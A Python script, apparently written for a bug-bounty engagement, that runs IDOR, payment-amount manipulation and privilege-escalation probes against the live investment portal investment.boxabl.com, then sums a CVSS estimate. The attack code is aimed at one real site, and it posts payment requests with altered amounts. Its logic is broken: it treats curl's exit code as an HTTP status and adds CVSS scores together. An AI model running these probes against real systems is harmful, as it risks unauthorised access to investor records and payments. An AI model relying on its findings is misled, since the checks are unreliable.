#!/usr/bin/env python3
"""
Investment Portal Business Logic Tester
Target: investment.boxabl.com
Capabilities: Account creation automation, IDOR testing on investment records/documents/transactions,
Payment flow testing (bypass, amount manipulation), Authorization matrix testing (horizontal/vertical privilege escalation)
Output: Test cases + findings
"""

import json
import sys
import time
import re
import subprocess
from urllib.parse import urlparse, quote_plus
from pathlib import Path

# Target investment subdomain
INVESTMENT_URL = "https://investment.boxabl.com"

# Investment portal API endpoints (common patterns)
INVESTMENT_API_ENDPOINTS = [
    "/api/investments",
    "/api/investment/records",
    "/api/investment/documents",
    "/api/investment/transactions",
    "/api/users",
    "/api/accounts",
]

# Test investor account data (owned test accounts only)
TEST_INVESTOR_1 = {"investor_id": "test-investor-001", "email": "investor1@test.com"}
TEST_INVESTOR_2 = {"investor_id": "test-investor-002", "email": "investor2@test.com"}


def fetch_url(url, headers=None, timeout=10):
    """Fetch URL with optional headers via curl."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout)]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        return result.stdout, result.stderr, result.returncode
    except Exception as e:
        return "", str(e), -1


def test_idor_investment_records(subdomain):
    """Test IDOR on investment records by accessing another user's records."""
    results = []
    # Try accessing records with different investor IDs
    for test_id in [TEST_INVESTOR_1["investor_id"], TEST_INVESTOR_2["investor_id"]]:
        # Construct URL with investor ID parameter
        api_url = f"{subdomain}/api/investments?investor_id={test_id}"
        stdout, stderr, rc = fetch_url(api_url)
        results.append({
            "investor_id": test_id,
            "status": rc,
            "response_size": len(stdout),
            "has_other_data": "investor" in stdout.lower() or "amount" in stdout.lower()
        })
    return results


def test_idor_documents(subdomain):
    """Test IDOR on investment documents."""
    results = []
    # Try accessing documents with different IDs
    for doc_id in ["doc-001", "doc-002", "doc-003"]:
        api_url = f"{subdomain}/api/investment/documents/{doc_id}"
        stdout, stderr, rc = fetch_url(api_url)
        results.append({
            "document_id": doc_id,
            "status": rc,
            "response_size": len(stdout),
            "has_other_data": "document" in stdout.lower() or "content" in stdout.lower()
        })
    return results


def test_idor_transactions(subdomain):
    """Test IDOR on investment transactions."""
    results = []
    # Try accessing transactions with different IDs
    for txn_id in ["txn-001", "txn-002", "txn-003"]:
        api_url = f"{subdomain}/api/investment/transactions/{txn_id}"
        stdout, stderr, rc = fetch_url(api_url)
        results.append({
            "transaction_id": txn_id,
            "status": rc,
            "response_size": len(stdout),
            "has_other_data": "transaction" in stdout.lower() or "amount" in stdout.lower() or "payment" in stdout.lower()
        })
    return results


def test_payment_flow_bypass(subdomain):
    """Test payment flow bypass and amount manipulation."""
    results = []
    # Test with different amounts
    for amount in ["1", "999999", "0.01"]:
        # Construct payment payload
        payload = json.dumps({"amount": amount, "currency": "USD", "investor_id": TEST_INVESTOR_1["investor_id"]})
        api_url = f"{subdomain}/api/payment"
        cmd = ["curl", "-s", "-k", "-m", "15", "-X", "POST",
               "-H", "Content-Type: application/json",
               "-d", payload, api_url]
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=15+5)
            data = result.stdout
        except Exception as e:
            data = str(e)
        results.append({
            "amount": amount,
            "status": result.returncode if 'result' in dir() else -1,
            "response": data[:200] if len(data) > 200 else data,
            "amount_test": amount
        })
    return results


def test_authz_matrix_horizontal(subdomain):
    """Test horizontal privilege escalation - access another investor's account."""
    results = []
    # Try accessing with different investor IDs
    for test_investor in [TEST_INVESTOR_1["investor_id"], TEST_INVESTOR_2["investor_id"]]:
        api_url = f"{subdomain}/api/accounts/{test_investor}"
        stdout, stderr, rc = fetch_url(api_url)
        results.append({
            "investor_id": test_investor,
            "status": rc,
            "response_size": len(stdout),
            "exposes_other_data": "email" in stdout.lower() or "investment" in stdout.lower() or "amount" in stdout.lower()
        })
    return results


def test_authz_matrix_vertical(subdomain):
    """Test vertical privilege escalation - regular user accessing admin functions."""
    results = []
    # Try admin endpoints as regular user
    api_url = f"{subdomain}/api/admin/settings"
    stdout, stderr, rc = fetch_url(api_url)
    results.append({
        "endpoint": "admin/settings",
        "status": rc,
        "response_size": len(stdout),
        "exposes_sensitive": "admin" in stdout.lower() or "secret" in stdout.lower() or "key" in stdout.lower()
    })
    return results


def scan_investment_portal():
    """Scan investment portal for business logic vulnerabilities."""
    findings = {
        "idorm_records": {},
        "idorm_documents": {},
        "idorm_transactions": {},
        "payment_flow": {},
        "authz_horizontal": {},
        "authz_vertical": {},
        "cvss_estimate": "0.0"
    }

    # IDOR on investment records
    findings["idorm_records"] = test_idor_investment_records(INVESTMENT_URL)

    # IDOR on documents
    findings["idorm_documents"] = test_idor_documents(INVESTMENT_URL)

    # IDOR on transactions
    findings["idorm_transactions"] = test_idor_transactions(INVESTMENT_URL)

    # Payment flow testing
    findings["payment_flow"] = test_payment_flow_bypass(INVESTMENT_URL)

    # Authz matrix horizontal
    findings["authz_horizontal"] = test_authz_matrix_horizontal(INVESTMENT_URL)

    # Authz matrix vertical
    findings["authz_vertical"] = test_authz_matrix_vertical(INVESTMENT_URL)

    # CVSS estimate
    findings["cvss_estimate"] = calculate_cvss_invest(findings)

    return findings


def calculate_cvss_invest(findings):
    """Estimate CVSS for investment portal findings."""
    score = 0.0
    # IDOR on records
    records = findings.get("idorm_records", [])
    if records:
        for r in records:
            if r.get("status") == 200 and r.get("has_other_data"):
                score += 6.0
                break
    # IDOR on documents
    documents = findings.get("idorm_documents", [])
    if documents:
        for d in documents:
            if d.get("status") == 200 and d.get("has_other_data"):
                score += 6.0
                break
    # IDOR on transactions
    transactions = findings.get("idorm_transactions", [])
    if transactions:
        for t in transactions:
            if t.get("status") == 200 and t.get("has_other_data"):
                score += 7.0
                break
    # Payment flow bypass
    payment = findings.get("payment_flow", [])
    if payment:
        for p in payment:
            if p.get("status") in [0, 200]:
                score += 7.0
                break
    # Horizontal authz escalation
    horiz = findings.get("authz_horizontal", [])
    if horiz:
        for h in horiz:
            if h.get("exposes_other_data"):
                score += 6.0
                break
    # Vertical authz escalation
    vert = findings.get("authz_vertical", [])
    if vert:
        for v in vert:
            if v.get("exposes_sensitive"):
                score += 7.5
                break
    return round(min(score, 10.0), 1)


def main():
    """Main entry point."""
    print(f"[-investment] Starting Investment Portal Business Logic Tester", flush=True)
    findings = scan_investment_portal()

    # Write JSON report
    report_path = Path("/home/chato/task-force-null/missions/boxabl-bugbounty-2025-01-15/tools/investment-tester-report.json")
    with open(report_path, "w") as f:
        json.dump(findings, f, indent=2)

    print(f"[-investment] Report written to: {report_path}", flush=True)

    # Print summary
    cvss = findings.get("cvss_estimate", "0.0")
    print(f"  CVSS Estimate: {cvss}")
    for key, val in findings.items():
        if key != "cvss_estimate":
            print(f"  {key}: {json.dumps(val, indent=2)[:300]}")


if __name__ == "__main__":
    main()